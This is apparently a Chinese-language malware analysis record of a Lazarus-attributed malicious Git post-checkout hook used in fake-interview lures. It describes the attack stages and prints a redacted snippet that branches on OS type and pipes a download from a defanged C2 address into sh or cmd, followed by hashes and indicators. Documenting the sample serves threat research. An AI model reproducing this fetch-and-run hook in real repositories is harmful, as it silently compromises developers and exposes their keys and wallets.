# [sample] APT 2026-07 朝鲜 Lazarus 组织三平台通吃恶意 Git Hook malicious_post-checkout.sh（一行 git checkout 同时收割 macOS/Linux/Windows 开发者实样）

* **攻击类型**：APT 供应链与开发者定向渗透（Contagious Interview / Operation Dream Job）· 跨平台恶意 Git Hook 无文件管道执行
* **活跃时间与地区**：2026-07-15 首次捕获（与同波次 `stage2_payload.js` / `stage3_load.js` 同日捕获） · 关联朝鲜 Lazarus 组织针对 macOS、Linux 与 Windows 全平台软件及 Web3 开发者的定向渗透行动（原文未披露具体受害人数或涉案金额）
* **涉事软件与样本**：恶意 Git 钩子脚本 `malicious_post-checkout.sh`（`500` B，家族归类 `Lazarus-GitHook-3OS`，情报标签 `ContagiousInterview, DPRK, githook, Lazarus, sh`）；滥用 Git 钩子机制（`.git/hooks/post-checkout` 或 `pre-commit`）、`git checkout`/`git commit`、`curl`/`wget` 及三平台解释器（`sh` / `cmd`）；硬编码裸 IP C2 载荷端点（已去活）`hxxp://144[.]172[.]103[.]226/301/301m`（macOS）、`hxxp://144[.]172[.]103[.]226/301/301l`（Linux）、`hxxp://144[.]172[.]103[.]226/301/301w`（Windows）；SHA-256 为 `a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c`；本地样本总库路径为 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/Lazarus-GitHook-3OS_a129de4fd4f1_a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.zip` 与 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/Lazarus-GitHook-3OS_a129de4fd4f1374a.sh`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：假借高薪远程面试代码审查投递带毒 Git 仓库

* **行为序列与强迫交互**：
  1. 攻击者以高薪远程技术面试、编程测试或项目代码审查为由（隶属 `Contagious Interview` / `Operation Dream Job` 战术体系），向目标开发者发送包含恶意 Git Hook 配置的代码仓库或压缩工程。
  2. 恶意脚本 `malicious_post-checkout.sh`（仅 `500` 字节）被预置或引导写入仓库的 `.git/hooks/post-checkout`（或 `pre-commit`）钩子位置（原档案未披露具体招聘话术对话截图或聊天全文）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：借 `git checkout` / `git commit` 零编译自动触发钩子脚本

* **行为序列与强迫交互**：
  1. 开发者无须手动运行项目代码或构建依赖，仅在终端执行常规仓库拉取、分支切换（`git checkout`）或提交（`git commit`）操作，Git 客户端即自动静默触发钩子脚本。
  2. 这一机制避开了开发者对运行 `npm install`、`python` 或二进制测试程序的常规警惕心理。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：基于 `$OSTYPE` 的跨三平台精准分流与无文件管道执行

* **行为序列与强迫交互**：
  1. 脚本触发后，立即读取环境变量 `$OSTYPE` 判断当前开发者终端的操作系统类型，并分流至三条不同下载与执行分支：
     * **macOS（`darwin*`）**：通过 `curl -s` 请求 `hxxp://144[.]172[.]103[.]226/301/301m` 并经管道交由 `sh` 无文件执行；
     * **Linux（`linux*`）**：通过 `wget -qO-` 请求 `hxxp://144[.]172[.]103[.]226/301/301l` 并经管道交由 `sh` 无文件执行；
     * **Windows Git Bash / Cygwin（`msys*` | `cygwin*`）**：通过 `curl -s` 请求 `hxxp://144[.]172[.]103[.]226/301/301w` 并经管道交由 `cmd` 无文件执行。
  2. 执行过程中的标准输出与状态回显被重定向至 `/dev/null`，以防止终端控制台暴露异常网络拉取痕迹。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：二阶段后门落地与开发者敏感资产收割

* **行为序列与强迫交互**：
  1. 对应操作系统的无文件二阶段远控后门在内存中或静默通道拉起后，开始针对开发者核心资产实施窃取。
  2. 窃密目标覆盖本地项目源代码、SSH 私钥、云端凭证及加密货币钱包数据（二阶段具体窃密指令位于远端分流后的 `301m`/`301l`/`301w` 载荷中，本 500 字节钩子负责跨平台无文件引导）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **载体格式与字节指纹**：POSIX Shell 脚本（`.sh`），实测体积仅 `500` 字节，文件头魔数 `0x23212f62`（ASCII `#!/b`，对应 `#!/bin/sh` 或 `#!/bin/bash` Shebang 头）。
* **三操作系统分支调度结构**：
  * 样本静态明文采用 `case "$OSTYPE"` 结构对开发终端环境变量进行多分支匹配，完整实现单脚本跨 macOS / Linux / Windows 覆盖（下列代码片段已对恶意 IP 协议与地址作去活脱敏）：
    ```sh
    case "$OSTYPE" in
      darwin*)  ... "hxxp://144[.]172[.]103[.]226/301/301m" ... | sh ;;
      linux*)   ... "hxxp://144[.]172[.]103[.]226/301/301l" ... | sh ;;
      msys*|cygwin*) ... "hxxp://144[.]172[.]103[.]226/301/301w" ... | cmd ;;
    esac
    ```
* **无文件管道投递与静默掩蔽**：
  * 分别利用各系统高概率预装的命令行下载器（macOS 与 Git Bash 使用 `curl -s ... -L`，Linux 使用 `wget -qO-`），不写入临时载荷文件而直接通过管道 `|` 交由 `sh` 或 `cmd` 解释执行，并将输出重定向至 `/dev/null`，大幅压缩磁盘落盘特征与终端交互可见度。
* **已提取网络指标（均已去活）**：
  * macOS 分支端点：`hxxp://144[.]172[.]103[.]226/301/301m`
  * Linux 分支端点：`hxxp://144[.]172[.]103[.]226/301/301l`
  * Windows 分支端点：`hxxp://144[.]172[.]103[.]226/301/301w`
* **关联父事件档案**：`wiki/[APT攻击] APT Campaigns/[APT] Lazarus Operation Dream Job LinkedIn假猎头带毒编程测试攻击.md`

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 原文未附外部网页报告链接（本档案为单包样本静态实证记录，关联父事件见同目录 `[APT] Lazarus Operation Dream Job LinkedIn假猎头带毒编程测试攻击.md`）。
* **真实下载样本**：
  * MalwareBazaar 样本归档：[MalwareBazaar（SHA-256：a129de4f）](https://bazaar.abuse.ch/sample/a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c/)
  * 完整 SHA-256：`a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c`
  * 本地样本总库原始归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/Lazarus-GitHook-3OS_a129de4fd4f1_a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.zip`
  * 本地样本总库解包载荷：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/Lazarus-GitHook-3OS_a129de4fd4f1374a.sh`
